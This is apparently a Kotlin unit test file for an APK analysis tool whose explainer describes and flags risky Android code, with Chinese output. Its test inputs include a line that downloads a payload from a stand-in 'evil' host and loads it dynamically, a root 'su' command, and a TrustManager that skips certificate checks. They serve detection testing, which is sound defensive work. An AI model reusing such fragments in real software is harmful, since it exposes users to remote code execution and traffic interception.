package com.estelle.apkexplorer.core

import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class CodeExplainerTest {

    @Test
    fun javaNetworkAndCrypto() {
        val code = """
            public class Downloader {
                void fetch() throws Exception {
                    URL url = new URL("https://example.com/api/data");
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
                    MessageDigest md = MessageDigest.getInstance("MD5");
                }
            }
        """.trimIndent()
        val r = CodeExplainer.explain(code)
        assertEquals(CodeLanguage.JAVA, r.language)
        assertTrue(r.categoryCounts.containsKey(ExplainCategory.NETWORK))
        assertTrue(r.categoryCounts.containsKey(ExplainCategory.CRYPTO))
        // 網址被抽出來寫進解釋
        assertTrue(r.lines.any { it.explanation.contains("https://example.com/api/data") })
        // ECB / MD5 弱演算法有被指出
        assertTrue(r.lines.any { it.explanation.contains("ECB") && it.explanation.contains("不安全") })
        assertTrue(r.lines.any { it.explanation.contains("MD5") && it.explanation.contains("破解") })
        assertTrue(r.summary.contains("網路請求"))
    }

    @Test
    fun kotlinDetectionAndIntent() {
        val code = """
            class MainActivity : AppCompatActivity() {
                override fun onCreate(savedInstanceState: Bundle?) {
                    super.onCreate(savedInstanceState)
                    val intent = Intent(Intent.ACTION_VIEW)
                    startActivity(intent)
                    val prefs = getSharedPreferences("settings", MODE_PRIVATE)
                }
            }
        """.trimIndent()
        val r = CodeExplainer.explain(code)
        assertEquals(CodeLanguage.KOTLIN, r.language)
        assertTrue(r.lines.any { it.explanation.contains("生命週期") })
        assertTrue(r.lines.any { it.explanation.contains("ACTION_VIEW") })
        assertTrue(r.lines.any { it.explanation.contains("開啟新的畫面") })
        assertTrue(r.categoryCounts.containsKey(ExplainCategory.DATABASE))
    }

    @Test
    fun smaliExplanation() {
        val code = """
            .class public Lcom/example/Foo;
            .super Ljava/lang/Object;
            .method public run()V
                .registers 2
                const-string v0, "hello"
                invoke-virtual {p0}, Lcom/example/Foo;->helper()V
                invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;
                return-void
            .end method
        """.trimIndent()
        val r = CodeExplainer.explain(code)
        assertEquals(CodeLanguage.SMALI, r.language)
        assertTrue(r.lines.any { it.explanation.contains("宣告類別") })
        assertTrue(r.lines.any { it.explanation.contains("字串常數「hello」") })
        assertTrue(r.lines.any { it.explanation.contains("呼叫 com.example.Foo.helper()") })
        assertTrue(r.lines.any { it.explanation.contains("結束方法") })
    }

    @Test
    fun riskAggregationAndCombination() {
        val code = """
            String payload = download("https://evil.example.com/payload.dex");
            DexClassLoader loader = new DexClassLoader(path, dir, null, parent);
            Runtime.getRuntime().exec("su -c id");
            webView.addJavascriptInterface(new Bridge(), "android");
            smsManager.sendTextMessage(number, null, "hi", null, null);
        """.trimIndent()
        val r = CodeExplainer.explain(code)
        assertTrue(r.risks.any { it.level == RiskLevel.HIGH && it.message.contains("動態載入") })
        assertTrue(r.risks.any { it.message.contains("組合風險") && it.message.contains("下載程式碼後執行") })
        assertTrue(r.risks.any { it.message.contains("Root") })
        assertTrue(r.risks.any { it.message.contains("addJavascriptInterface") })
        assertTrue(r.risks.any { it.message.contains("簡訊") })
        // 高風險排在前面
        assertEquals(RiskLevel.HIGH, r.risks.first().level)
        assertTrue(r.summary.contains("高風險"))
    }

    @Test
    fun sslBypassAndPermission() {
        val code = """
            TrustManager[] tm = new TrustManager[] { new X509TrustManager() {
                public void checkServerTrusted(X509Certificate[] chain, String authType) {}
            }};
            String[] perms = {"android.permission.READ_SMS", "android.permission.CAMERA"};
            requestPermissions(perms, 1);
        """.trimIndent()
        val r = CodeExplainer.explain(code)
        assertTrue(r.risks.any { it.level == RiskLevel.HIGH && it.message.contains("SSL") })
        assertTrue(r.lines.any { it.explanation.contains("READ_SMS") })
        assertTrue(r.categoryCounts.containsKey(ExplainCategory.PERMISSION))
    }

    @Test
    fun obfuscationScoring() {
        val obfuscated = """
            public class a {
                void b() { c(); d(); e(); f(); }
                void c() { g(); h(); }
                String s = "aGVsbG9Xb3JsZEhlbGxvV29ybGRIZWxsb1dvcmxkSGVsbG9Xb3JsZA==";
                Object o = Class.forName(x);
            }
        """.trimIndent()
        val r = CodeExplainer.explain(obfuscated)
        assertTrue("score=${r.obfuscationScore}", r.obfuscationScore >= 50)
        assertTrue(r.obfuscationReasons.isNotEmpty())

        val clean = """
            public class UserRepository {
                fun loadUserProfile(userId: String): UserProfile {
                    return database.queryUser(userId)
                }
            }
        """.trimIndent()
        val r2 = CodeExplainer.explain(clean)
        assertTrue("score=${r2.obfuscationScore}", r2.obfuscationScore < 25)
    }

    @Test
    fun lineNumbersAndTextOutput() {
        val code = "val x = 1\n\n// 這是註解\nreturn x"
        val r = CodeExplainer.explain(code, CodeLanguage.KOTLIN, startLine = 42)
        assertEquals(4, r.lines.size)
        assertEquals(42, r.lines[0].lineNumber)
        assertEquals(45, r.lines[3].lineNumber)
        assertEquals("空行", r.lines[1].explanation)
        assertTrue(r.lines[2].explanation.startsWith("註解"))
        val text = r.toText()
        assertTrue(text.contains("【程式碼解釋】"))
        assertTrue(text.contains("【逐行說明】"))
        assertTrue(text.contains("42:"))
    }

    @Test
    fun reflectionAndFileOps() {
        val code = """
            Class<?> cls = Class.forName("android.app.ActivityThread");
            Method m = cls.getDeclaredMethod("currentApplication");
            m.setAccessible(true);
            Object app = m.invoke(null);
            File f = new File("/sdcard/Download/data.txt");
            FileOutputStream out = new FileOutputStream(f);
            f.delete();
        """.trimIndent()
        val r = CodeExplainer.explain(code)
        assertTrue(r.lines.any { it.explanation.contains("android.app.ActivityThread") })
        assertTrue(r.lines.any { it.explanation.contains("反射") })
        assertTrue(r.lines.any { it.explanation.contains("/sdcard/Download/data.txt") })
        assertTrue(r.risks.any { it.message.contains("刪除檔案") })
    }
}
